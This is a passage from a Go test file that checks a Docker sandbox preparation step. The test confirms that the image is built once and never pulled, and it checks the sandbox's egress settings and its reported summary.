				Backend:     sandboxrt.NewDocker(sandboxrt.DockerConfig{EnvDir: t.TempDir(), Launcher: launcher}),
				Mounts:      []Mount{{Src: ws, Dst: ws}},
				Home:        t.TempDir(),
				EgressMode:  tc.mode,
				EgressAllow: []string{"example.com"},
				OpenEgress: func(sandboxrt.HostGatewayFunc, bool) (sandboxrt.EgressEndpoint, error) {
					return sandboxrt.EgressEndpoint{RelayAddr: "tcp://127.0.0.1:1", RelayKey: "key", Close: func() error { return nil }}, nil
				},
			})
			if err != nil {
				t.Fatalf("Prepare() error = %v", err)
			}
			t.Cleanup(func() {
				if err := p.Close(context.Background()); err != nil {
					t.Errorf("Prepared.Close() error = %v", err)
				}
			})
			calls, err := os.ReadFile(log)
			if err != nil {
				t.Fatal(err)
			}
			if n := strings.Count(string(calls), "\nbuild "); n != 1 {
				t.Fatalf("Prepare() ran docker build %d times, want once", n)
			}
			if strings.Contains(string(calls), "\npull ") {
				t.Fatalf("Prepare() ran docker pull for an unpublished image; calls:\n%s", calls)
			}
			if p.Summary != tc.wantSummary {
				t.Fatalf("Prepare().Summary = %q, want %q", p.Summary, tc.wantSummary)
			}
			if got := p.NoBoundary() != ""; got != tc.wantProblem {
				t.Fatalf("Prepare().NoBoundary() = %q, want a problem %v", p.NoBoundary(), tc.wantProblem)
			}
		})
	}
}
